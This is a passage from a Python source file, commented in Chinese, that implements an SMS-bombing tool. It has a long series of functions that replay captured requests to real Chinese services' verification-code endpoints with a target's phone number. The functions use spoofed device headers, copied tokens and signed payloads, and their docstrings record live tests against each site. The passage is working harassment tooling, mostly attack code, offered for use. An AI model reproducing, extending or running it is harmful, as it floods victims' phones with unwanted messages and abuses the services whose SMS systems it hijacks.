            logger.info(f'daoran dry-run：连通性检查异常 {e}')
        return None

    payload = {'phoneNumber': '19900000000', 'project': 'lyhxcx', 'userId': '215d049b47e9e4f4666bf96848ad2775', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'item': 'o3'}
    payload['phoneNumber'] = phone
    try:
        r = s.post('https://fly.daoran.tv/API_UBP/send/login/code', json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'daoran失败：请求异常 {e}')
        return None

    logger.info(f'----daoran{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 10000000:
        return body
    logger.info(f'daoran失败：{j.get("text") or j.get("code")}')
    return None


def cdrtc(tab, browser, phone, dry_run=True):
    """205 成都轨道交通（www.cdrtc.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_045，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://www.cdrtc.cn/anvrnumapi/vrnumbera/auth/sendAuthCode
           form mobile=<手机号>&type=bind
        -> {"code":200,"message":"success"}                          # 成功
        非法号 12345 -> {"code":"500","message":"sendAuthCode.arg1: 无效的手机号"}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'cdrtc失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'okhttp-okgo/jeasonlzy', 'apiInfo': '{"brand":"vivo","buildVersion":"5","channel":"4","model":"iPA2375","osInfo":"Jovi OSDPD2221_A_14.1.7.31.W10.V000L1","phone":"","plat":"android","version":"1.1.2","userId":346421,"platformCode":"android"}', 'Authorization': 'Bearer eyJraWQiOiIzNDY0MjFfMSIsInR5cCI6IkpXVCIsImFsZyI6IkhTMjU2In0.eyJpc3MiOiJ4eHh4eHgiLCJleHAiOjM5Mjk0NDUxNTB9.fnm-zQYDptTtnD0Y_sU29H-xaEgR-9DLPaqYUanWNa8', 'Content-Type': 'application/x-www-form-urlencoded'})

    if dry_run:
        try:
            r = s.get('https://www.cdrtc.cn/', timeout=10)
            logger.info(f'cdrtc dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'cdrtc dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://www.cdrtc.cn/anvrnumapi/vrnumbera/auth/sendAuthCode',
                   data={'mobile': phone, 'type': 'bind'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'cdrtc失败：请求异常 {e}')
        return None

    logger.info(f'----cdrtc{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'cdrtc失败：{j.get("message") or j.get("code")}')
    return None


def sxweiyong(tab, browser, phone, dry_run=True):
    """206 随行微用（api.sxweiyong.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_051，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      GET https://api.sxweiyong.com/qmd/sms?phone=<手机号>
        -> {"code":200,"msg":"操作成功","data":{"uuid":"..."}}       # 成功
        非法号 12345 -> {"code":500,"msg":"请输入正确的手机号！！","data":{}}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'sxweiyong失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Authorization': '', 'deviceType': 'android', 'device': 'DEVICE:vivo, MODEL: iPA2375, SDK: 34, VERSION.RELEASE: 14, DISPLAY: DPD2221_A_14.1.7.31.W10.V000L1, FINGERPRINT: vivo/DPD2307/DPD2307:14/UP1A.231005.007/compiler03131033:user/release-keys, ID: UP1A.231005.007', 'version': '1.6.2', 'User-Agent': 'okhttp/3.12.13'})

    if dry_run:
        try:
            r = s.get('https://api.sxweiyong.com/', timeout=10)
            logger.info(f'sxweiyong dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'sxweiyong dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.get('https://api.sxweiyong.com/qmd/sms', params={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'sxweiyong失败：请求异常 {e}')
        return None

    logger.info(f'----sxweiyong{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'sxweiyong失败：{j.get("msg") or j.get("code")}')
    return None


def vqiot(tab, browser, phone, dry_run=True):
    """207 微企物联（api.app.vqiot.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_052，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://api.app.vqiot.com/login/sendVerificationCode?mobile=<手机号>
        -> {"code":200,"message":"成功","result":"验证码发送成功"}   # 成功
        非法号 12345 -> {"code":201,"message":"请输入正确的手机号","result":null}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'vqiot失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'token': '', 'appId': 'sdbj6a8xhgwm', 'sign': '1fb04c0626cdae949c47a6f018366f3f', 'timestamp': '1798213013087', 'nonce': 'fC1lXn', 'appPackageName': 'com.dqme.youge', 'version': 'v3.0', 'grayversion': '283722700600378019', 'User-Agent': 'okhttp/3.14.9'})

    if dry_run:
        try:
            r = s.get('https://api.app.vqiot.com/', timeout=10)
            logger.info(f'vqiot dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'vqiot dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://api.app.vqiot.com/login/sendVerificationCode',
                   params={'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'vqiot失败：请求异常 {e}')
        return None

    logger.info(f'----vqiot{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'vqiot失败：{j.get("message") or j.get("code")}')
    return None


def gzjingzhen(tab, browser, phone, dry_run=True):
    """208 贵州晶珍（zyj.gzjingzhen.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_053，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://zyj.gzjingzhen.com/api/v2/sms/send?phone=<手机号>
        -> {"code":200,"success":true,"data":60,...}                # 成功
        非法号 12345 -> {"code":500,"message":"手机号格式不正确"}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'gzjingzhen失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Authorization': '', 'Accept': 'application/json, text/plain, */*', 'distributorId': '2713', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json;c=utf-8;'})

    if dry_run:
        try:
            r = s.get('https://zyj.gzjingzhen.com/', timeout=10)
            logger.info(f'gzjingzhen dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'gzjingzhen dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://zyj.gzjingzhen.com/api/v2/sms/send',
                   params={'phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'gzjingzhen失败：请求异常 {e}')
        return None

    logger.info(f'----gzjingzhen{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'gzjingzhen失败：{j.get("message") or j.get("code")}')
    return None


def daojia(tab, browser, phone, dry_run=True):
    """209 58到家（user.daojia.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_062，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://user.daojia.com/mobile/getcode?cityid=1
           form uid=&bu=101&mobile=<手机号>&newVersion=1
        -> {"code":0,"desc":"成功"}                  # 成功
        非法号 12345 -> {"code":80,"desc":"手机号不合法"}

    成功判定：code == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'daojia失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 16; PJE110 Build/TP1A.220905.001) jiazheng/android/9.4.10.0', 'imei-en': 'B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E', 'c': 'c4334241404613668294f66c04b5c00f', 'mobile-board': 'PJE110', 'mobile': '', 'modle': '', 'i': '1', 'd-version': '9.4.10.0', 'cityid': '1', 'version': '9.4.10.0', 'uidmi': '', 'nonce': '19706709-29b2-4e96-9813-33dbebe88e55', 'token': '', 'uid': '', 'caller': 'djandroid', 'imei-real-en': '', 'appid': '22', 'd-appid': '101', 'channelid': 'oppo', 'mobile-version': '16', 'timestamp': '1781951904261', 'Cookie': 'djfrtappversion=9.4.10.0;dj_imei_en=B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E;dj_log_uuid=fd94e554f70a49b1a74e202e9efdc21a;dj_cityid=1;djclient=22;dj_scwidth=1080;dj_os=android;dj_location_detail=%E4%BA%94%E9%81%93%E5%8F%A3;djfrtimei_en=B18C3951EFDECEE24D3CBA5B0371986417202C29D28E8294916A6DE80240E2EB2FAA02158B159002EAFC7E2BD144625E;djfrtappid=58daojiaapp-jiazheng-android;dj_scheight=2208;dj_addr_id=%E6%B5%B7%E6%B7%80%E5%8C%BA;dj_usergroup=1;dj_bideviceid_en=;app_location=0,0;dj_appversion=9.4.10.0;dj_current_cityid=;djbusiness=101;isNewUser=0;app_usergroup=1;dj_current_location_detail=;dj_current_cityname=;dj_appid=22;dj_appchannel=oppo;dj_current_location=%2C;djfrtimei=ffffffff94e8f6f5000000001a248dd9;dj_cityname=%E5%8C%97%E4%BA%AC;dj_appname=58daojiaapp-jiazheng-android;dj_location=116.3367130000%2C39.9930060000;'})

    if dry_run:
        try:
            r = s.get('https://www.daojia.com/', timeout=10)
            logger.info(f'daojia dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'daojia dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://user.daojia.com/mobile/getcode', params={'cityid': '1'},
                   data={'uid': '', 'bu': '101', 'mobile': phone, 'newVersion': '1'}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'daojia失败：请求异常 {e}')
        return None

    logger.info(f'----daojia{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0:
        return body
    logger.info(f'daojia失败：{j.get("desc") or j.get("code")}')
    return None


def loncin(tab, browser, phone, dry_run=True):
    """210 隆鑫（iot-api.loncinindustries.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_087，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://iot-api.loncinindustries.com/api/login/login-monile-verify
           body = 手机号（纯字符串）
        -> {"success":true,"message":"操作成功！","code":200}      # 成功
        非法号 12345 -> {"success":false,"message":"手机号格式错误","code":500}

    成功判定：success is True 或 code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'loncin失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Content-Language': 'zh_CN', 'Platform': 'ANDROID', 'Mansuoid': '', 'Blade-Auth': '', 'Version': '1.3.1', 'PhoneModel': 'vivo_iPA2375', 'Source': 'VOGE', 'Content-Type': 'application/json; charset=utf-8', 'User-Agent': 'okhttp/4.9.3'})

    if dry_run:
        try:
            r = s.get('https://iot-api.loncinindustries.com/', timeout=10)
            logger.info(f'loncin dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'loncin dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://iot-api.loncinindustries.com/api/login/login-monile-verify',
                   data=phone, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'loncin失败：请求异常 {e}')
        return None

    logger.info(f'----loncin{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('success') is True or j.get('code') == 200:
        return body
    logger.info(f'loncin失败：{j.get("message") or j.get("code")}')
    return None


def taichangwang(tab, browser, phone, dry_run=True):
    """211 太常网（ztypappapi.taichangwang.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_091，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://ztypappapi.taichangwang.cn/v1/account/send-sms
           JSON {"type": 2, "user_phone": "<手机号>"}
        -> {"message":"操作成功","statusCode":200,"code":200}        # 成功
        非法号 12345 -> {"message":"手机号码格式不正确","statusCode":200,"code":0}

    成功判定：code == 200。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'taichangwang失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'X-Request-From': 'MobileApp', 'X-Request-Referer': 'wx3edd4ae2d7432758', 'NoEncryption': '1', 'osName': 'vivo', 'deviceBrand': 'vivo', 'User-Agent': 'uni-app-x/4.87', 'Content-Type': 'application/json; charset=utf-8'})

    if dry_run:
        try:
            r = s.get('https://ztypappapi.taichangwang.cn/', timeout=10)
            logger.info(f'taichangwang dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'taichangwang dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://ztypappapi.taichangwang.cn/v1/account/send-sms',
                   json={'type': 2, 'user_phone': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'taichangwang失败：请求异常 {e}')
        return None

    logger.info(f'----taichangwang{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 200:
        return body
    logger.info(f'taichangwang失败：{j.get("message") or j.get("code")}')
    return None


def magneton(tab, browser, phone, dry_run=True):
    """212 磁石（www.magneton.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_092，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://www.magneton.com/whitebeardoctor/api/v1/authentication/retrieveSMSCode
           JSON {"countryCode":"86","mobileNumber":"<手机号>","device":{...},"landerId":""}
        -> {"result":{"code":1,"message":"发送验证码成功"}}     # 成功
        非法号 12345 -> {"result":{"code":2,"message":"手机号格式错误"}}

    成功判定：result.code == 1。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'magneton失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Content-Type': 'application/json; charset=UTF-8', 'User-Agent': 'okhttp/4.12.0'})

    if dry_run:
        try:
            r = s.get('https://www.magneton.com/', timeout=10)
            logger.info(f'magneton dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'magneton dry-run：连通性检查异常 {e}')
        return None

    payload = {'countryCode': '86', 'mobileNumber': '19900000000', 'device': {'appName': 'WhiteBearDoctor', 'appVersion': '2.8', 'countryCode': 'CN', 'currencyCode': 'CNY', 'deviceId': '100d8559081756db47d', 'deviceName': 'Vivo iPA2375', 'languageCode': 'zh', 'latitude': '', 'locationEnabled': 0, 'longitude': '', 'machineModel': 'iPA2375', 'manufacturer': 'vivo', 'notificationEnabled': 0, 'platform': 1, 'systemName': 'Android', 'systemVersion': '14', 'timeZoneInterval': 28800}, 'landerId': ''}
    payload['mobileNumber'] = phone
    try:
        r = s.post('https://www.magneton.com/whitebeardoctor/api/v1/authentication/retrieveSMSCode',
                   json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'magneton失败：请求异常 {e}')
        return None

    logger.info(f'----magneton{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    res = j.get('result') or {}
    if isinstance(res, dict) and res.get('code') == 1:
        return body
    logger.info(f'magneton失败：{res.get("message") if isinstance(res, dict) else res}')
    return None


def cqjjb(tab, browser, phone, dry_run=True):
    """214 重庆家教帮（api.cqjjb.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_106，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://api.cqjjb.cn/api/user/v2/common/sendCode
           JSON {"mobile": "<手机号>"}
        -> {"code":1,"data":[],"msg":"发送成功"}            # 成功
        非法号 12345 -> {"code":0,"data":[],"msg":"手机号码不正确"}

    成功判定：code == 1。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'cqjjb失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/4G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json', 'token': '', 'Referer': 'https://servicewechat.com/wxf9f56c27e6f577db/27/page-frame.html'})

    if dry_run:
        try:
            r = s.get('https://api.cqjjb.cn/', timeout=10)
            logger.info(f'cqjjb dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'cqjjb dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://api.cqjjb.cn/api/user/v2/common/sendCode',
                   json={'mobile': phone}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'cqjjb失败：请求异常 {e}')
        return None

    logger.info(f'----cqjjb{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1:
        return body
    logger.info(f'cqjjb失败：{j.get("msg") or j.get("code")}')
    return None


def fjszws(tab, browser, phone, dry_run=True):
    """215 福建数字政法（gateway.smartzone.fjszws.cn:27002）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_107，此前双测通过但未用的余量；site17 未占用）。

    2026-12-25 实测（随机号 + 非法号 12345 双测）：
      POST https://gateway.smartzone.fjszws.cn:27002/auth/sendSms
           JSON {"phone":"<手机号>","type":4}
        -> {"retCode":"000","retMsg":"操作成功"}      # 成功
        非法号 12345 -> retCode 非 000（手机号格式错误）

    成功判定：retCode == "000"（或 code == 200）。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'fjszws失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/WIFI Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'Referer': 'https://servicewechat.com/wx63a08dfae51259c8/93/page-frame.html'})

    if dry_run:
        try:
            r = s.get('https://gateway.smartzone.fjszws.cn:27002/', timeout=10)
            logger.info(f'fjszws dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'fjszws dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://gateway.smartzone.fjszws.cn:27002/auth/sendSms',
                   json={'phone': phone, 'type': 4}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'fjszws失败：请求异常 {e}')
        return None

    logger.info(f'----fjszws{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('retCode')) == '000' or j.get('code') == 200:
        return body
    logger.info(f'fjszws失败：{j.get("retMsg") or j.get("msg") or j.get("retCode")}')
    return None


def henankejia(tab, browser, phone, dry_run=True):
    """216 河南科佳（mallapp.henankejia.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_108，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://mallapp.henankejia.com/app-api/member/auth/send-sms-code
           JSON {"mobile":"<手机号>","scene":1}
        -> {"code":0,"msg":"success","data":true}                  # 成功
        非法号 12345 -> 400 手机号格式不正确

    成功判定：code == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'henankejia失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/4G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'terminal': '10', 'platform': 'WechatMiniProgram', 'tenant-id': '1', 'accept': '*/*', 'Referer': 'https://servicewechat.com/wx3d1c105e19b69221/49/page-frame.html'})

    if dry_run:
        try:
            r = s.get('https://mallapp.henankejia.com/', timeout=10)
            logger.info(f'henankejia dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'henankejia dry-run：连通性检查异常 {e}')
        return None

    try:
        r = s.post('https://mallapp.henankejia.com/app-api/member/auth/send-sms-code',
                   json={'mobile': phone, 'scene': 1}, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'henankejia失败：请求异常 {e}')
        return None

    logger.info(f'----henankejia{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0:
        return body
    logger.info(f'henankejia失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def qdjk(tab, browser, phone, dry_run=True):
    """219 青岛健康（m.qdjk.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_114，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://m.qdjk.cn/opm-account/api/v2/auth/sms/send
           JSON {"mobile":"<手机号>","type":1,"code":"uh@PPVEQ^AlER"}
        -> {"code":0,"msg":"成功"}                  # 成功
        非法号 12345 -> {"code":3,"msg":"非法手机号"}

    成功判定：code == 0。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'qdjk失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'platform': '2', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json'})

    if dry_run:
        try:
            r = s.get('https://m.qdjk.cn/', timeout=10)
            logger.info(f'qdjk dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'qdjk dry-run：连通性检查异常 {e}')
        return None

    payload = {'mobile': '19900000000', 'type': 1, 'code': 'uh@PPVEQ^AlER'}
    payload['mobile'] = phone
    try:
        r = s.post('https://m.qdjk.cn/opm-account/api/v2/auth/sms/send',
                   json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'qdjk失败：请求异常 {e}')
        return None

    logger.info(f'----qdjk{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 0:
        return body
    logger.info(f'qdjk失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def qmbabys(tab, browser, phone, dry_run=True):
    """220 宝妈宝爸（qmbabys.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_115，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://qmbabys.com/api/Sms/send
           form url=Sms%2Fsend&method=post&mobile=<手机号>&event=login&comefrom=app&timestamp=1784626924&userid=undefined&randnum=&apitoken=&versioncode=348&wgtversion=3.4.8
        -> {"code":1,"msg":"发送成功"}             # 成功
        非法号 12345 -> {"code":0,"msg":"手机号不正确"}

    成功判定：code == 1。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'qmbabys失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'token': '', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded'})

    if dry_run:
        try:
            r = s.get('https://qmbabys.com/', timeout=10)
            logger.info(f'qmbabys dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'qmbabys dry-run：连通性检查异常 {e}')
        return None

    payload = {'url': 'Sms%2Fsend', 'method': 'post', 'mobile': '19900000000', 'event': 'login', 'comefrom': 'app', 'timestamp': '1784626924', 'userid': 'undefined', 'randnum': '', 'apitoken': '', 'versioncode': '348', 'wgtversion': '3.4.8'}
    payload['mobile'] = phone
    try:
        r = s.post('https://qmbabys.com/api/Sms/send', data=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'qmbabys失败：请求异常 {e}')
        return None

    logger.info(f'----qmbabys{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if j.get('code') == 1:
        return body
    logger.info(f'qmbabys失败：{j.get("msg") or j.get("message") or j.get("code")}')
    return None


def doctorbella(tab, browser, phone, dry_run=True):
    """221 博士贝拉（api.doctorbella.cn）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_116，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST https://api.doctorbella.cn/ai-companion/member/login/code
           JSON {"mobile":"+86<手机号>","version":"1.1.12","extension":{...}}
        -> {"code":"0","message":"成功"}             # 成功
        非法号 12345 -> code 100100101，手机号格式不正确

    成功判定：code == "0"。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'doctorbella失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'Accept': 'application/json, text/plain, */*', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json'})

    if dry_run:
        try:
            r = s.get('https://api.doctorbella.cn/', timeout=10)
            logger.info(f'doctorbella dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
            logger.info(f'doctorbella dry-run：连通性检查异常 {e}')
        return None

    payload = {'mobile': '+8619900000000', 'version': '1.1.12', 'extension': {'platform': 'android', 'terminal': 'vivo-14', 'uniPlatform': 'app', 'oaid': '97593b844370ce7adf3985123c81b89c122629a7e443ff70700866f66279391d'}}
    payload['mobile'] = '+86' + phone
    try:
        r = s.post('https://api.doctorbella.cn/ai-companion/member/login/code',
                   json=payload, timeout=15)
        body = r.text
    except Exception as e:
        logger.info(f'doctorbella失败：请求异常 {e}')
        return None

    logger.info(f'----doctorbella{mask_phone(phone)}----：{body[:200]}')
    try:
        j = r.json()
    except Exception:
        return None
    if str(j.get('code')) == '0':
        return body
    logger.info(f'doctorbella失败：{j.get("message") or j.get("msg") or j.get("code")}')
    return None


def chuangyinzi(tab, browser, phone, dry_run=True):
    """223 创银子（tcapp.chuangyinzi.com）——来自 GitHub joyear08/sms-boom 的 sms.py 捕获重放
    （send_123，send_001–130 半区，此前双测通过但未用的余量；site17 未占用）。

    2026-12-26 实测（随机号 + 非法号 12345 双测）：
      POST http://tcapp.chuangyinzi.com/api/code/getcode
           form appType=2&appVersion=3.2.4&phone=<手机号>&codeType=0
        -> {"code":1,"info":"验证码发送成功","success":true}   # 成功
        非法号 12345 -> 手机号格式错误

    成功判定：code == 1 或 success is True。
    """
    try:
        import requests
    except Exception as e:
        logger.info(f'chuangyinzi失败：缺少 requests（{e}）')
        return None

    s = requests.Session()
    s.trust_env = False
    s.proxies = {}
    s.headers.update({'User-Agent': 'okhttp-okgo/jeasonlzy', 'Accept-Language': 'zh-CN,zh;q=0.8', 'Content-Type': 'application/x-www-form-urlencoded'})

    if dry_run:
        try:
            r = s.get('http://tcapp.chuangyinzi.com/', timeout=10)
            logger.info(f'chuangyinzi dry-run 通过（站点连通 HTTP {r.status_code}）')
        except Exception as e:
